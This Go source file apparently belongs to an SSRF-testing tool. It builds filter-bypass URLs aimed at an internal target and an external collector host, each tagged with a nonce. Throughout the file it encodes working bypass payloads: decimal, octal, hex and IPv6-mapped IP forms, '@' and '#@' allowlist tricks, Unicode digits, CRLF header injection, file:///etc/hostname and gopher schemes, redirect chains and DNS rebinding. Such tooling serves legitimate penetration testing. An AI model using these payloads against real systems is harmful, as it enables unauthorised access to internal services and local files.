package main

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net"
	"regexp"
	"strconv"
	"strings"
)

var reNonce = regexp.MustCompile(`\bu[0-9a-f]{8}\b`)

func novoNonce() string {
	b := make([]byte, 4)
	if _, err := rand.Read(b); err != nil {
		panic("sem entropia para o nonce: " + err.Error())
	}
	return "u" + hex.EncodeToString(b)
}

type destino struct {
	Raw    string
	Scheme string
	Host   string
	Porta  string
	Path   string
	EhIP   bool
	V4     uint32
}

func (d destino) hostPorta() string {
	if d.Porta == "" {
		return d.Host
	}
	return d.Host + ":" + d.Porta
}

func (d destino) portaEfetiva() string {
	if d.Porta != "" {
		return d.Porta
	}
	if d.Scheme == "https" {
		return "443"
	}
	return "80"
}

func parseDestino(raw string) (destino, error) {
	d := destino{Raw: raw}
	s := raw
	i := strings.Index(s, "://")
	if i < 0 {
		return d, fmt.Errorf("URL sem esquema: %q (use http://... ou https://...)", raw)
	}
	d.Scheme = strings.ToLower(s[:i])
	resto := s[i+3:]
	j := strings.IndexAny(resto, "/?#")
	autoridade := resto
	if j >= 0 {
		autoridade, d.Path = resto[:j], resto[j:]
	}
	if k := strings.LastIndex(autoridade, "@"); k >= 0 {
		autoridade = autoridade[k+1:]
	}
	if strings.HasPrefix(autoridade, "[") {
		if k := strings.Index(autoridade, "]"); k >= 0 {
			d.Host = autoridade[:k+1]
			if k+1 < len(autoridade) && autoridade[k+1] == ':' {
				d.Porta = autoridade[k+2:]
			}
		} else {
			return d, fmt.Errorf("IPv6 sem ']': %q", raw)
		}
	} else if k := strings.LastIndex(autoridade, ":"); k >= 0 {
		d.Host, d.Porta = autoridade[:k], autoridade[k+1:]
	} else {
		d.Host = autoridade
	}
	if d.Host == "" {
		return d, fmt.Errorf("URL sem host: %q", raw)
	}
	if ip := net.ParseIP(d.Host); ip != nil {
		if v4 := ip.To4(); v4 != nil {
			d.EhIP = true
			d.V4 = uint32(v4[0])<<24 | uint32(v4[1])<<16 | uint32(v4[2])<<8 | uint32(v4[3])
		}
	}
	return d, nil
}

func v4Decimal(u uint32) string { return strconv.FormatUint(uint64(u), 10) }

func v4Octal(u uint32) string {
	p := make([]string, 4)
	for i := 0; i < 4; i++ {
		o := (u >> uint(24-8*i)) & 0xff
		if o == 0 {
			p[i] = "0"
		} else {
			p[i] = "0" + strconv.FormatUint(uint64(o), 8)
		}
	}
	return strings.Join(p, ".")
}

func v4HexInteiro(u uint32) string { return fmt.Sprintf("0x%08x", u) }

func v4HexOctetos(u uint32) string {
	p := make([]string, 4)
	for i := 0; i < 4; i++ {
		p[i] = fmt.Sprintf("0x%02x", (u>>uint(24-8*i))&0xff)
	}
	return strings.Join(p, ".")
}

func v4Curto3(u uint32) string {
	return fmt.Sprintf("%d.%d.%d", u>>24, (u>>16)&0xff, u&0xffff)
}

func v4Curto2(u uint32) string {
	return fmt.Sprintf("%d.%d", u>>24, u&0xffffff)
}

func v4Pontilhado(u uint32) string {
	return fmt.Sprintf("%d.%d.%d.%d", u>>24, (u>>16)&0xff, (u>>8)&0xff, u&0xff)
}

func v4Tracejado(u uint32) string {
	return fmt.Sprintf("%d-%d-%d-%d", u>>24, (u>>16)&0xff, (u>>8)&0xff, u&0xff)
}

func v4Mapeado(u uint32) string { return "[::ffff:" + v4Pontilhado(u) + "]" }
func v4MapeadoHex(u uint32) string {
	return fmt.Sprintf("[::ffff:%04x:%04x]", u>>16, u&0xffff)
}
func v4MapeadoLongo(u uint32) string {
	return fmt.Sprintf("[0:0:0:0:0:ffff:%04x:%04x]", u>>16, u&0xffff)
}

var circulados = []rune{'⓪', '①', '②', '③', '④', '⑤', '⑥', '⑦', '⑧', '⑨'}

func unicodeCirculado(s string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= '0' && r <= '9' {
			b.WriteRune(circulados[r-'0'])
			continue
		}
		b.WriteRune(r)
	}
	return b.String()
}

func unicodeLargo(s string) string {
	var b strings.Builder
	for _, r := range s {
		switch {
		case r >= '0' && r <= '9':
			b.WriteRune(rune(0xFF10 + (r - '0')))
		case r == '.':
			b.WriteRune('．')
		default:
			b.WriteRune(r)
		}
	}
	return b.String()
}

type Candidato struct {
	Fam      string
	Nota     string
	Papel    string
	URL      string
	Nonce    string
	Ponto    string
	Controle string
}

func (c Candidato) rotulo() string {
	if c.Nota == "" {
		return c.Fam + "/" + c.Papel
	}
	return c.Fam + ":" + c.Nota + "/" + c.Papel
}

type gerador struct {
	dest      destino
	coletor   destino
	permitido string
	dnsSufixo string
	redirBase string
	rebindSuf string
}

func (g *gerador) caminho(papel, fam, nonce string) string {
	if papel == "coletor" {
		return "/" + fam + "/" + nonce
	}
	p := g.dest.Path
	if p == "" {
		return "/?" + nonce
	}
	if strings.Contains(p, "?") {
		return p + "&" + nonce
	}
	return p + "?" + nonce
}

var famOrdem = []string{
	"dec", "oct", "hex", "curto", "v6map", "v6alt",
	"userinfo", "sufixo", "pontofinal", "unicode", "encode", "crlf",
	"dns", "esquema", "porta", "redirect", "rebind",
}

var famDesc = map[string]string{
	"dec":        "IPv4 como inteiro decimal (inet_aton)",
	"oct":        "IPv4 em octal com zero à esquerda",
	"hex":        "IPv4 em hexadecimal, inteiro e por octeto",
	"curto":      "formas curtas do inet_aton (3 e 2 partes)",
	"v6map":      "IPv4 mapeado em IPv6 ([::ffff:a.b.c.d])",
	"v6alt":      "escritas alternativas do mesmo IPv6",
	"userinfo":   "credencial no userinfo, o lado errado do @",
	"sufixo":     "sufixo enganoso de allowlist (endsWith)",
	"pontofinal": "ponto final de FQDN",
	"unicode":    "dígitos NFKC/IDNA (circulados e de largura total)",
	"encode":     "percent-encode simples e duplo no host",
	"crlf":       "%0d%0a no host: quebra a requisição do fetcher",
	"dns":        "nome público que RESOLVE para o destino",
	"esquema":    "confusão de esquema e de barra",
	"porta":      "escritas alternativas da porta",
	"redirect":   "cadeia 302 que sai do que foi validado",
	"rebind":     "DNS rebinding com TTL 0 (TOCTOU)",
}

func (g *gerador) gerar(fam string) ([]Candidato, string) {
	var out []Candidato
	add := func(papel, nota, u string) {
		n := novoNonce()
		u = strings.ReplaceAll(u, "{{n}}", n)
		out = append(out, Candidato{Fam: fam, Nota: nota, Papel: papel, URL: u, Nonce: n})
	}
	comHost := func(papel string, d destino, host string) string {
		porta := ""
		if d.Porta != "" {
			porta = ":" + d.Porta
		}
		return d.Scheme + "://" + host + porta + g.caminho(papel, fam, "{{n}}")
	}

	switch fam {
	case "dec", "oct", "hex", "curto", "v6map", "v6alt", "unicode", "dns":
		if !g.dest.EhIP {
			return nil, "o -alvo não é um IPv4 literal"
		}
	}

	switch fam {
	case "dec":
		add("interno", "", comHost("interno", g.dest, v4Decimal(g.dest.V4)))
		if g.coletor.EhIP {
			add("coletor", "", comHost("coletor", g.coletor, v4Decimal(g.coletor.V4)))
		}
	case "oct":
		add("interno", "", comHost("interno", g.dest, v4Octal(g.dest.V4)))
		if g.coletor.EhIP {
			add("coletor", "", comHost("coletor", g.coletor, v4Octal(g.coletor.V4)))
		}
	case "hex":
		add("interno", "inteiro", comHost("interno", g.dest, v4HexInteiro(g.dest.V4)))
		add("interno", "octetos", comHost("interno", g.dest, v4HexOctetos(g.dest.V4)))
		if g.coletor.EhIP {
			add("coletor", "inteiro", comHost("coletor", g.coletor, v4HexInteiro(g.coletor.V4)))
			add("coletor", "octetos", comHost("coletor", g.coletor, v4HexOctetos(g.coletor.V4)))
		}
	case "curto":
		add("interno", "3-partes", comHost("interno", g.dest, v4Curto3(g.dest.V4)))
		add("interno", "2-partes", comHost("interno", g.dest, v4Curto2(g.dest.V4)))
		if g.dest.V4>>24 == 127 {
			add("interno", "unspecified", comHost("interno", g.dest, "0.0.0.0"))
			add("interno", "unspecified-curto", comHost("interno", g.dest, "0"))
		}
		if g.coletor.EhIP {
			add("coletor", "3-partes", comHost("coletor", g.coletor, v4Curto3(g.coletor.V4)))
		}
	case "v6map":
		add("interno", "pontilhado", comHost("interno", g.dest, v4Mapeado(g.dest.V4)))
		add("interno", "hex", comHost("interno", g.dest, v4MapeadoHex(g.dest.V4)))
		if g.coletor.EhIP {
			add("coletor", "pontilhado", comHost("coletor", g.coletor, v4Mapeado(g.coletor.V4)))
		}
	case "v6alt":
		add("interno", "longo", comHost("interno", g.dest, v4MapeadoLongo(g.dest.V4)))
		if g.dest.V4>>24 == 127 {
			add("interno", "loopback-v6", comHost("interno", g.dest, "[::1]"))
			add("interno", "loopback-v6-longo", comHost("interno", g.dest, "[0:0:0:0:0:0:0:1]"))
		}
	case "unicode":
		add("interno", "circulado", comHost("interno", g.dest, unicodeCirculado(v4Pontilhado(g.dest.V4))))
		add("interno", "largura-total", comHost("interno", g.dest, unicodeLargo(v4Pontilhado(g.dest.V4))))
	case "userinfo":
		if g.permitido == "" {
			return nil, "sem -permitido"
		}
		add("interno", "arroba", g.dest.Scheme+"://ok."+g.permitido+"@"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
		add("interno", "cerquilha", g.dest.Scheme+"://"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}")+"#@"+g.permitido+"/")
		add("interno", "arroba-dupla", g.dest.Scheme+"://"+g.permitido+"@"+g.permitido+"@"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
		add("interno", "arroba-backslash", g.dest.Scheme+"://"+g.permitido+"\\@"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
		add("interno", "interrogacao", g.dest.Scheme+"://"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}")+"?@"+g.permitido+"/")
		add("coletor", "arroba", g.coletor.Scheme+"://ok."+g.permitido+"@"+g.coletor.hostPorta()+g.caminho("coletor", fam, "{{n}}"))
	case "sufixo":
		if g.permitido == "" {
			return nil, "sem -permitido"
		}
		add("interno", "url-endswith", g.dest.Scheme+"://"+g.dest.hostPorta()+"/{{n}}/."+g.permitido)
		add("coletor", "url-endswith", g.coletor.Scheme+"://"+g.coletor.hostPorta()+"/{{n}}/."+g.permitido)
		if !g.coletor.EhIP {
			add("coletor", "prefixo-enganoso", g.coletor.Scheme+"://"+g.permitido+"."+g.coletor.hostPorta()+g.caminho("coletor", fam, "{{n}}"))
		}
	case "pontofinal":
		alvoNome := g.dest.Host
		if g.dest.EhIP {
			if g.dnsSufixo == "" {
				return nil, "o -alvo é IP literal e não há -dns-sufixo para formar um FQDN"
			}
			alvoNome = v4Tracejado(g.dest.V4) + "." + g.dnsSufixo
		}
		add("interno", "", g.dest.Scheme+"://"+alvoNome+".{{porta}}"+g.caminho("interno", fam, "{{n}}"))
		if !g.coletor.EhIP {
			add("coletor", "", g.coletor.Scheme+"://"+g.coletor.Host+".{{cporta}}"+g.caminho("coletor", fam, "{{n}}"))
		}
	case "encode":
		if g.permitido != "" {
			add("interno", "barra-no-userinfo", g.dest.Scheme+"://"+g.permitido+"%2f@"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
			add("interno", "barra-dupla-codificada", g.dest.Scheme+"://"+g.permitido+"%252f@"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
			add("coletor", "barra-no-userinfo", g.coletor.Scheme+"://"+g.permitido+"%2f@"+g.coletor.hostPorta()+g.caminho("coletor", fam, "{{n}}"))
		}
		add("interno", "barras-codificadas", g.dest.Scheme+":%2f%2f"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
		if len(out) == 0 {
			return nil, "sem -permitido"
		}
	case "crlf":
		add("interno", "host", g.dest.Scheme+"://"+g.dest.hostPorta()+"%0d%0aX-Urlbend:%20nonce-{{n}}"+g.dest.Path)
		add("coletor", "path", g.coletor.Scheme+"://"+g.coletor.hostPorta()+"/crlf%0d%0aX-Urlbend:%20nonce-{{n}}")
	case "dns":
		if g.dnsSufixo == "" {
			return nil, "sem -dns-sufixo"
		}
		add("interno", "tracejado", comHost("interno", g.dest, v4Tracejado(g.dest.V4)+"."+g.dnsSufixo))
		add("interno", "pontilhado", comHost("interno", g.dest, v4Pontilhado(g.dest.V4)+"."+g.dnsSufixo))
		if g.coletor.EhIP {
			add("coletor", "tracejado", comHost("coletor", g.coletor, v4Tracejado(g.coletor.V4)+"."+g.dnsSufixo))
		}
	case "esquema":
		add("interno", "sem-esquema", "//"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
		add("interno", "barra-invertida", g.dest.Scheme+":/\\/\\"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
		add("interno", "caixa", "hTtP://"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
		add("interno", "barra-fullwidth", g.dest.Scheme+":／／"+g.dest.hostPorta()+g.caminho("interno", fam, "{{n}}"))
		add("interno", "file", "file:///etc/hostname?"+"{{n}}")
		add("interno", "gopher", "gopher://"+g.dest.Host+":"+g.dest.portaEfetiva()+"/gopher/{{n}}")
		add("coletor", "sem-esquema", "//"+g.coletor.hostPorta()+g.caminho("coletor", fam, "{{n}}"))
	case "porta":
		add("interno", "zeros", g.dest.Scheme+"://"+g.dest.Host+":00"+g.dest.portaEfetiva()+g.caminho("interno", fam, "{{n}}"))
		add("coletor", "zeros", g.coletor.Scheme+"://"+g.coletor.Host+":00"+g.coletor.portaEfetiva()+g.caminho("coletor", fam, "{{n}}"))
	case "redirect":
		if g.redirBase == "" {
			return nil, "sem -redir"
		}
		add("redir", "", g.redirBase+"/h1/{{n}}")
	case "rebind":
		if g.rebindSuf == "" {
			return nil, "sem -rebind"
		}
		add("rebind", "", g.dest.Scheme+"://{{n}}."+g.rebindSuf+":"+g.coletor.portaEfetiva()+"/rebind/x")
	default:
		return nil, "família desconhecida"
	}

	for i := range out {
		out[i].URL = strings.NewReplacer(
			".{{porta}}", "."+portaSufixo(g.dest),
			".{{cporta}}", "."+portaSufixo(g.coletor),
		).Replace(out[i].URL)
	}
	return out, ""
}

func portaSufixo(d destino) string {
	if d.Porta == "" {
		return ""
	}
	return ":" + d.Porta
}

func nonceUnico(c Candidato) bool {
	return strings.Count(c.URL, c.Nonce) == 1 && reNonce.FindString(c.URL) == c.Nonce
}
